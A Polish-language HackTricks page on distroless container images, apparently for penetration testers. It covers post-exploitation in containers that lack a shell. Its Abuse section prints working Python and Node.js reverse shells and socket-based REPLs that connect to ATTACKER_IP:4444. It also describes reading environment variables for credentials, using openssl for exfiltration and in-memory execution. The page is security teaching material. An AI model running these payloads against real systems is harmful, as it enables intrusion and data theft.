# <span class="translation-source-anchor" id="distroless-containers"></span>Kontenery Distroless

{{#include ../../../banners/hacktricks-training.md}}

## <span class="translation-source-anchor" id="overview"></span>Omówienie

Obraz kontenera **distroless** zawiera **minimalny zestaw komponentów uruchomieniowych niezbędnych do działania jednej konkretnej aplikacji**, celowo pomijając typowe narzędzia dystrybucji, takie jak menedżery pakietów, powłoki i duże zestawy ogólnych narzędzi przestrzeni użytkownika. W praktyce obrazy distroless często zawierają tylko plik binarny aplikacji lub środowisko uruchomieniowe, biblioteki współdzielone, zestawy certyfikatów i bardzo ograniczony układ systemu plików. <sup>[[1]](#references)</sup>

Nie chodzi o to, że distroless stanowi nowy mechanizm izolacji na poziomie jądra. Distroless to **strategia projektowania obrazów**. Zmienia to, co jest dostępne **wewnątrz** systemu plików kontenera, a nie sposób, w jaki jądro izoluje kontener. To rozróżnienie ma znaczenie, ponieważ distroless wzmacnia środowisko głównie przez ograniczenie tego, czego może użyć atakujący po uzyskaniu możliwości wykonywania kodu. Nie zastępuje przestrzeni nazw, seccomp, capabilities, AppArmor, SELinux ani żadnego innego mechanizmu izolacji środowiska uruchomieniowego.

## <span class="translation-source-anchor" id="why-distroless-exists"></span>Dlaczego powstało Distroless

Obrazy distroless służą przede wszystkim do ograniczania:

- rozmiaru obrazu
- złożoności operacyjnej obrazu
- liczby pakietów i plików binarnych, które mogą zawierać luki w zabezpieczeniach
- liczby narzędzi dostępnych domyślnie atakującemu po przejęciu systemu

Dlatego obrazy distroless są popularne w produkcyjnych wdrożeniach aplikacji. Kontener, który nie zawiera powłoki ani menedżera pakietów i ma niemal całkowity brak ogólnych narzędzi, zwykle łatwiej obsługiwać operacyjnie i trudniej nadużyć interaktywnie po jego przejęciu.

Przykłady znanych rodzin obrazów w stylu distroless:

- obrazy distroless firmy Google <sup>[[1]](#references)</sup>
- utwardzone/minimalne obrazy Chainguard <sup>[[2]](#references)</sup>

Sprawdź dokładny tag obrazu, aby ustalić, czy obciążenie ma powłokę. [Obrazy debugowania Google Distroless](https://github.com/GoogleContainerTools/distroless#debug-images), w tym warianty `:debug` i `:debug-nonroot`, zawierają powłokę BusyBox. Zachowaj te warianty na potrzeby rozwiązywania problemów, a w przypadku obciążeń produkcyjnych, które mają działać bez powłoki, wybierz odpowiadający im obraz inny niż debugowania.

## <span class="translation-source-anchor" id="what-distroless-does-not-mean"></span>Czym Distroless nie jest

Kontener distroless **nie jest**:

- automatycznie uruchamiany bez uprawnień roota
- automatycznie nieuprzywilejowany
- automatycznie tylko do odczytu
- automatycznie chroniony przez seccomp, AppArmor lub SELinux
- automatycznie bezpieczny przed ucieczką z kontenera

Nadal można uruchomić obraz distroless z opcją `--privileged`, współdzieleniem przestrzeni nazw hosta, niebezpiecznymi montowaniami bind lub zamontowanym gniazdem środowiska uruchomieniowego. W takim scenariuszu obraz może być minimalny, ale kontener nadal może być katastrofalnie niebezpieczny. Distroless zmienia **powierzchnię ataku w przestrzeni użytkownika**, a nie **granicę zaufania jądra**.

## <span class="translation-source-anchor" id="typical-operational-characteristics"></span>Typowe cechy operacyjne

Gdy przejmiesz kontrolę nad kontenerem distroless, zwykle najpierw zauważysz, że powszechne założenia przestają być prawdziwe. Może nie być `sh`, `bash`, `ls`, `id` ani `cat`, a czasem nawet środowiska opartego na libc, które działałoby zgodnie z oczekiwaniami wynikającymi ze znanych technik. Wpływa to zarówno na atakujących, jak i obrońców, ponieważ brak narzędzi zmienia sposób debugowania, reagowania na incydenty i działań po uzyskaniu dostępu.

Najczęstsze schematy to:

- środowisko uruchomieniowe aplikacji jest dostępne, ale niewiele poza nim
- ładunki oparte na powłoce zawodzą, bo nie ma powłoki
- typowe jednolinijkowe polecenia do rekonesansu zawodzą, bo brakuje pomocniczych plików binarnych
- często obecne są również zabezpieczenia systemu plików, takie jak główny system plików tylko do odczytu lub opcja `noexec` w zapisywalnych lokalizacjach tmpfs

To połączenie zwykle sprawia, że ludzie zaczynają mówić o „uzbrajaniu distroless”.

## <span class="translation-source-anchor" id="distroless-and-post-exploitation"></span>Distroless a działania po uzyskaniu dostępu

Głównym wyzwaniem po stronie atakującego w środowisku distroless nie zawsze jest początkowe zdalne wykonanie kodu (RCE). Często ważniejsze jest to, co następuje później. Jeśli zaatakowane obciążenie umożliwia wykonywanie kodu w środowisku uruchomieniowym języka, takiego jak Python, Node.js, Java lub Go, możesz być w stanie wykonywać dowolną logikę, ale nie za pomocą typowych w innych celach linuksowych procesów pracy opartych na powłoce.

Oznacza to, że działania po uzyskaniu dostępu często zmierzają w jednym z trzech kierunków:

1. **Bezpośrednio wykorzystaj istniejące środowisko uruchomieniowe języka** , aby rozpoznać środowisko, otwierać gniazda, odczytywać pliki lub przygotowywać dodatkowe ładunki.
2. **Załaduj własne narzędzia do pamięci** , jeśli system plików jest tylko do odczytu lub zapisywalne lokalizacje są montowane z opcją `noexec`.
3. **Wykorzystaj istniejące pliki binarne obecne już w obrazie** , jeśli aplikacja lub jej zależności zawierają coś nieoczekiwanie przydatnego.

## <span class="translation-source-anchor" id="abuse"></span>Nadużycie

### <span class="translation-source-anchor" id="enumerate-the-runtime-you-already-have"></span>Rozpoznaj dostępne środowisko uruchomieniowe

W wielu kontenerach distroless nie ma powłoki, ale nadal jest dostępne środowisko uruchomieniowe aplikacji. Jeśli celem jest usługa w Pythonie, Python jest dostępny. Jeśli celem jest Node.js, dostępny jest Node. Często zapewnia to wystarczającą funkcjonalność do wyliczania plików, odczytywania zmiennych środowiskowych, otwierania powłok zwrotnych i przygotowywania wykonania w pamięci, bez uruchamiania `/bin/sh`.

Prosty przykład w Pythonie:

```bash
python3 - <<'PY'
import os, socket, subprocess
print("uid", os.getuid())
print("cwd", os.getcwd())
print("env keys", list(os.environ)[:20])
print("root files", os.listdir("/")[:30])
PY
```

Prosty przykład w Node.js:

```bash
node -e 'const fs=require("fs"); console.log(process.getuid && process.getuid()); console.log(fs.readdirSync("/").slice(0,30)); console.log(Object.keys(process.env).slice(0,20));'
```

Impact:

- odzyskiwanie zmiennych środowiskowych, często zawierających dane uwierzytelniające lub adresy usług
- wyliczanie zawartości systemu plików bez użycia `/bin/ls`
- identyfikowanie ścieżek z prawem zapisu i zamontowanych sekretów

### <span class="translation-source-anchor" id="interactive-runtime-without-binsh"></span>Interaktywny runtime bez `/bin/sh`

Jeśli obraz nie zawiera `sh` ani `bash`, klasyczna powłoka zwrotna oparta na powłoce nie zadziała. W takiej sytuacji zamiast uruchamiać nieistniejącą powłokę, należy udostępnić interaktywną sesję w zainstalowanym środowisku uruchomieniowym danego języka.

Na przykład ten ładunek Pythona przekierowuje interaktywną konsolę Pythona przez gniazdo:

```bash
python3 - <<'PY'
import code, socket, sys
s = socket.create_connection(("ATTACKER_IP", 4444))
stream = s.makefile("rw", buffering=1)
sys.stdin = sys.stdout = sys.stderr = stream
code.interact(local=globals())
PY
```

Równoważne podejście w Node.js może wykonywać kod JavaScript otrzymany przez gniazdo. Jest to REPL JavaScriptu, a nie powłoka systemu operacyjnego; operacje na systemie plików, procesach i sieci trzeba wykonywać za pomocą interfejsów API Node.js:

```bash
node -e 'const net=require("net");const s=net.connect(4444,"ATTACKER_IP");s.on("data",d=>{try{s.write(String(eval(d.toString()))+"\n")}catch(e){s.write(String(e)+"\n")}});'
```

Oba przykłady wymagają łączności wychodzącej i dostępnego interpretera, a ich możliwości ograniczają się do funkcji udostępnianych przez ten interpreter.

Jeśli obraz nieoczekiwanie zawiera `/bin/sh`, klasyczne ładunki powłoki wspomagane interpreterem nadal mogą być przydatne. Pokazano je osobno, ponieważ nie są naprawdę pozbawione powłoki:

```bash
# Python plus an existing /bin/sh
python3 - <<'PY'
import os, pty, socket
s = socket.create_connection(("ATTACKER_IP", 4444))
for fd in (0, 1, 2):
    os.dup2(s.fileno(), fd)
pty.spawn("/bin/sh")
PY

# Node.js plus an existing /bin/sh
node -e 'const net=require("net"),cp=require("child_process");const s=net.connect(4444,"ATTACKER_IP",()=>{const p=cp.spawn("/bin/sh",[]);s.pipe(p.stdin);p.stdout.pipe(s);p.stderr.pipe(s);});'
```

Starszy wzorzec pętli poleceń w Pythonie również jest przydatny, gdy istnieje `/bin/sh`, ale interaktywny PTY jest niewygodny. Zachowano go tutaj, wyraźnie wskazując jego rzeczywistą zależność: `subprocess.run(..., shell=True)` wywołuje powłokę systemową, dlatego **nie** jest to technika niewymagająca powłoki.

```bash
python3 -c '
import subprocess
while True:
    cmd = input("sh> ")
    if cmd.strip() in ("exit", "quit"):
        break
    result = subprocess.run(cmd, shell=True, capture_output=True, text=True)
    print(result.stdout, end="")
    print(result.stderr, end="")
'
```

### <span class="translation-source-anchor" id="full-example-no-shell-python-command-loop"></span>Pełny przykład: pętla poleceń w Pythonie bez powłoki

Jeśli obraz zawiera Pythona, ale w ogóle nie ma powłoki, lokalny REPL Pythona nadal może służyć do inspekcji systemu plików, środowiska i sieci:

```bash
python3 - <<'PY'
namespace = {}
while True:
    source = input("py> ")
    if source.strip() in ("exit", "quit"):
        break
    try:
        result = eval(source, namespace)
        if result is not None:
            print(repr(result))
    except SyntaxError:
        exec(source, namespace)
PY
```

Ta pętla nie wywołuje `/bin/sh`. Bezpośrednio oblicza wyrażenia i instrukcje Pythona, dlatego operacje trzeba wykonywać za pomocą interfejsów API Pythona, a nie poleceń powłoki. Mimo tego ograniczenia może nadal zapewnić wiele możliwości podstawowej powłoki: wyliczanie zawartości systemu plików i zmiennych środowiskowych, dostęp do danych, aktywność sieciową oraz przygotowywanie kolejnych ładunków za pośrednictwem zainstalowanego środowiska uruchomieniowego.

### <span class="translation-source-anchor" id="in-memory-tool-execution"></span>Wykonywanie narzędzi w pamięci

Obrazy Distroless często łączą się z:

- `readOnlyRootFilesystem: true`
- zapisywalnym, ale z flagą `noexec` systemem tmpfs, takim jak `/dev/shm`
- brakiem narzędzi do zarządzania pakietami

Takie połączenie sprawia, że klasyczne procedury „pobierz plik binarny na dysk i uruchom go” są zawodne. W takich przypadkach głównym rozwiązaniem stają się techniki wykonywania kodu w pamięci.

Poświęcona temu strona znajduje się tutaj:

{{#ref}}
../../linux-basics/bypass-linux-restrictions/bypass-fs-protections-read-only-no-exec-distroless/
{{#endref}}

Najbardziej przydatne techniki to:

- `memfd_create` + `execve` za pośrednictwem środowisk uruchomieniowych skryptów <sup>[[4]](#references)</sup>
- DDexec / EverythingExec
- memexec
- memdlopen

W przypadku usługi w Pythonie, Node.js lub PHP punktem wejścia może być błąd aplikacji, taki jak wstrzyknięcie szablonu, zanieczyszczenie prototypu lub niebezpieczna ewaluacja. Jeśli umożliwia on wykonanie kodu wewnątrz procesu, technika `/proc/self/mem` może uruchomić program ładujący bez powłoki ani pliku wykonywalnego na dysku. Nadal oznacza to wykonanie z tożsamością procesu kontenera; do ucieczki z kontenera potrzebna jest słabość w odrębnej granicy środowiska uruchomieniowego lub hosta. Wymagania wstępne opisano w sekcji [techniki dla systemów tylko do odczytu/noexec/distroless](../../linux-basics/bypass-linux-restrictions/bypass-fs-protections-read-only-no-exec-distroless/README.md).

### <span class="translation-source-anchor" id="existing-binaries-already-in-the-image"></span>Istniejące pliki binarne już obecne w obrazie

Niektóre obrazy distroless nadal zawierają pliki binarne niezbędne do działania, które mogą być przydatne po przejęciu. Często obserwowanym przykładem jest `openssl`, ponieważ aplikacje czasami potrzebują go do zadań związanych z kryptografią lub TLS.

Szybki wzorzec wyszukiwania:

```bash
find / -type f \( -name openssl -o -name busybox -o -name wget -o -name curl \) 2>/dev/null
```

Jeśli dostępny jest `openssl`, można go użyć do:

- nawiązywania wychodzących połączeń TLS
- eksfiltracji danych za pośrednictwem dozwolonego kanału ruchu wychodzącego
- przygotowywania danych ładunku w postaci zakodowanych/zaszyfrowanych bloków

Dokładny sposób nadużycia zależy od tego, co faktycznie jest zainstalowane, ale ogólna zasada jest taka, że distroless nie oznacza „braku jakichkolwiek narzędzi”; oznacza „znacznie mniej narzędzi niż w standardowym obrazie dystrybucji”.

## <span class="translation-source-anchor" id="checks"></span>Kontrole

Celem tych kontroli jest ustalenie, czy obraz rzeczywiście jest distroless w praktyce oraz które pliki binarne środowiska uruchomieniowego lub pomocnicze są nadal dostępne po przeprowadzeniu ataku.

```bash
find / -maxdepth 2 -type f 2>/dev/null | head -n 100          # Very small rootfs is common in distroless images
which sh bash ash busybox python python3 node java 2>/dev/null   # Identify which runtime or shell primitives exist
cat /etc/os-release 2>/dev/null                                # Often missing or minimal
mount | grep -E ' /( |$)|/dev/shm'                             # Check for read-only rootfs and writable tmpfs
```

Na co warto zwrócić uwagę:

- Jeśli nie ma powłoki, ale dostępne jest środowisko uruchomieniowe, takie jak Python lub Node, działania po przeprowadzeniu ataku powinny przejść na wykonywanie kodu za pośrednictwem tego środowiska.
- Jeśli główny system plików jest tylko do odczytu, a `/dev/shm` jest zapisywalny, ale ma ustawioną opcję `noexec`, techniki wykonywania kodu z pamięci stają się znacznie bardziej przydatne.
- Jeśli dostępne są programy pomocnicze, takie jak `openssl`, `busybox` lub `java`, mogą zapewnić wystarczającą funkcjonalność, aby przygotować dalszy dostęp.

## <span class="translation-source-anchor" id="runtime-defaults"></span>Domyślne ustawienia środowiska uruchomieniowego

| Obraz / styl platformy | Stan domyślny | Typowe zachowanie | Typowe ręczne osłabianie zabezpieczeń |
| --- | --- | --- | --- |
| Obrazy w stylu Google Distroless | Z założenia minimalne środowisko użytkownika | Bez powłoki, menedżera pakietów — tylko zależności aplikacji i środowiska uruchomieniowego | dodawanie warstw do debugowania, powłok sidecar, kopiowanie busyboxa lub narzędzi |
| Minimalne obrazy Chainguard | Z założenia minimalne środowisko użytkownika | Ograniczony zestaw pakietów, często przeznaczony dla jednego środowiska uruchomieniowego lub usługi | używanie `:latest-dev` lub wariantów debugowania, kopiowanie narzędzi podczas kompilacji |
| Obciążenia Kubernetes korzystające z obrazów Distroless | Zależy od konfiguracji Poda | Distroless dotyczy tylko środowiska użytkownika; poziom bezpieczeństwa Poda nadal zależy od jego specyfikacji i domyślnych ustawień środowiska uruchomieniowego | dodawanie efemerycznych kontenerów debugujących, montowanie woluminów hosta, ustawianie Poda w trybie uprzywilejowanym |
| Docker / Podman uruchamiający obrazy Distroless | Zależy od flag uruchomieniowych | Minimalny system plików, ale bezpieczeństwo środowiska uruchomieniowego nadal zależy od flag i konfiguracji demona | `--privileged`, współdzielenie przestrzeni nazw hosta, montowanie gniazda środowiska uruchomieniowego, zapisywalne montowania wiązane hosta |

Najważniejsze jest to, że Distroless to **właściwość obrazu**, a nie ochrona zapewniana przez środowisko uruchomieniowe. Jego zaleta polega na ograniczeniu zawartości dostępnej w systemie plików po przejęciu. Często stosuje się kompilacje wieloetapowe, aby narzędzia do budowania nie trafiły do obrazu końcowego. <sup>[[3]](#references)</sup>

## <span class="translation-source-anchor" id="related-pages"></span>Powiązane strony

Informacje o obejściach zabezpieczeń systemu plików i wykonywaniu kodu w pamięci, często potrzebnych w środowiskach Distroless:

{{#ref}}
../../linux-basics/bypass-linux-restrictions/bypass-fs-protections-read-only-no-exec-distroless/
{{#endref}}

Informacje o nadużyciach związanych ze środowiskiem uruchomieniowym kontenerów, gniazdami i montowaniami, które nadal dotyczą obciążeń Distroless:

{{#ref}}
runtime-api-and-daemon-exposure.md
{{#endref}}

{{#ref}}
sensitive-host-mounts.md
{{#endref}}

## <span class="translation-source-anchor" id="references"></span>Źródła

- [1] [GoogleContainerTools — obrazy kontenerów Distroless](https://github.com/GoogleContainerTools/distroless)
- [2] [Dokumentacja obrazów Chainguard](https://edu.chainguard.dev/chainguard/chainguard-images/)
- [3] [Docker Docs - Multi-stage builds](https://docs.docker.com/build/building/multi-stage/)
- [4] [`memfd_create(2)` — strona podręcznika systemu Linux](https://man7.org/linux/man-pages/man2/memfd_create.2.html)

{{#include ../../../banners/hacktricks-training.md}}
